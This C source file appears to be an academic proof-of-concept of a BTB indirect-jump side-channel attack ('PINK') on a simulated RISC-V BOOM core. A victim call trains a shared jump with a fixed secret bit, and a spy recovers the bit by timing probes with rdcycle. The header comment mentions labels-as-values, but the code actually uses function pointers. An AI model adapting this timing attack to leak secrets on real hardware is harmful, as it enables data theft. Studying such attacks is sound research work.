// PINK (Pointer-based INdirect jump with Known targets) side-channel attack.
//
// Target: the BTB's indirect-branch target prediction for a single static
// unconditional indirect jump site. Unlike BRAD-v1/v2 (which exploit the
// BIM's 2-bit saturating-counter direction state), an indirect jump's BTB
// entry just remembers the LAST target taken from that PC -- so it needs
// only ONE training call, not a multi-round saturating counter. Mechanism
// follows the description in Chavda, "Side-Channel Attacks in RISC-V BOOM
// Front-End," VT thesis, 2023, Ch.7 -- original implementation using GCC's
// labels-as-values extension, not copied from the thesis's prototype figure.
//
// Threat model: same-privilege-level covert channel (victim and spy are two
// call sites in one U-mode binary) -- see PROJECT_NOTES.md S4.4 on the open
// question of attempting a true cross-privilege split instead.
//
// No new BOOM config needed: the thesis reports PINK succeeds "in all
// combinations of modules, as long as the BTB is enabled" (Table 9.1) --
// it never touches the backing predictor (TAGE/gshare/tournament), only the
// BTB's indirect-target slot. Run against plain SmallBoomV3Config.
//
// Build:
//   riscv64-unknown-elf-gcc -O0 -static -mcmodel=medany -fno-common \
//     -specs=htif_nano.specs pink.c -o pink.riscv
//
// Run:
//   make CONFIG=SmallBoomV3Config run-binary       BINARY=/path/to/pink.riscv
//   make CONFIG=SmallBoomV3Config run-binary-debug BINARY=/path/to/pink.riscv   (with waveform)

#include <stdint.h>
#include <stdio.h>

#define ATTACK_ROUNDS 1000   // total rounds; split evenly between the two guesses

// The secret: which jump target the victim takes. In a real attack this is
// attacker-unknown; fixed here so we can check the spy's inferred guess
// against ground truth.
static volatile uint8_t secret_bit = 1;

static volatile uint32_t sink;

static inline uint64_t rdcycle(void) {
    uint64_t c;
    asm volatile ("rdcycle %0" : "=r"(c));
    return c;
}

// THE SHARED INDIRECT JUMP SITE.
// Both victim and spy call this function with an input value; the jump
// target is computed from that value, so the single static goto *target
// instruction inside is the one BTB entry both parties contend over.
// Mark noinline so the compiler can't give victim and spy separate copies
// of the jump (which would defeat the whole collision -- see the BRAD-v1
// disassembly caveat; the same risk applies here).
__attribute__((noinline))
static void t1_fn(void) { sink += 1; }

__attribute__((noinline))
static void t2_fn(void) { sink += 2; }

__attribute__((noinline))
static void indir_jump(int val) {
    void (*fp)(void) = val ? t2_fn : t1_fn;
    fp();
}

// Victim: jumps according to the secret. One call is enough to set the
// BTB's last-target slot for this PC toward the secret's direction --
// unlike BRAD's 2-bit counter, there's no saturating state to warm up.
static inline void victim_train(void) {
    indir_jump(secret_bit);
}

// Spy: jumps according to a known guess, timed. If the guess matches
// whatever the victim last set, the BTB predicts correctly (fast); if not,
// the core mispredicts the indirect jump and pays a pipeline-flush penalty
// (slow). Measuring which guess is consistently fast reveals secret_bit.
static inline uint64_t spy_probe(int guess) {
    uint64_t t0 = rdcycle();
    indir_jump(guess);
    uint64_t t1 = rdcycle();
    return t1 - t0;
}

int main(void) {
    uint64_t match_total = 0, mismatch_total = 0;
    int match_count = 0, mismatch_count = 0;

    for (int round = 0; round < ATTACK_ROUNDS; round++) {

        // --- Stage 1: victim sets the shared BTB entry toward secret_bit.
        victim_train();

        // --- Stage 2: spy probes with ONE guess this round (alternating
        // guesses across rounds, not within a round, so the second probe
        // doesn't immediately overwrite the state the first probe just read).
        int guess = round % 2;
        uint64_t t = spy_probe(guess);

        // We know secret_bit here only to LABEL the result for validation;
        // a real attacker wouldn't know it and would instead compare the
        // aggregate timing across many guess=0 trials vs many guess=1
        // trials to see which guess is systematically faster.
        if (guess == secret_bit) {
            match_total += t; match_count++;
        } else {
            mismatch_total += t; mismatch_count++;
        }
    }

    printf("secret_bit = %d\n", secret_bit);
    printf("guess MATCHED secret:    n=%d avg=%lu cycles  (expect: fast / predicted)\n",
           match_count, match_count ? (unsigned long)(match_total / match_count) : 0);
    printf("guess MISMATCHED secret: n=%d avg=%lu cycles  (expect: slow / mispredicted)\n",
           mismatch_count, mismatch_count ? (unsigned long)(mismatch_total / mismatch_count) : 0);
    printf("sink (ignore, prevents dead-code elim): %u\n", sink);

    return 0;
}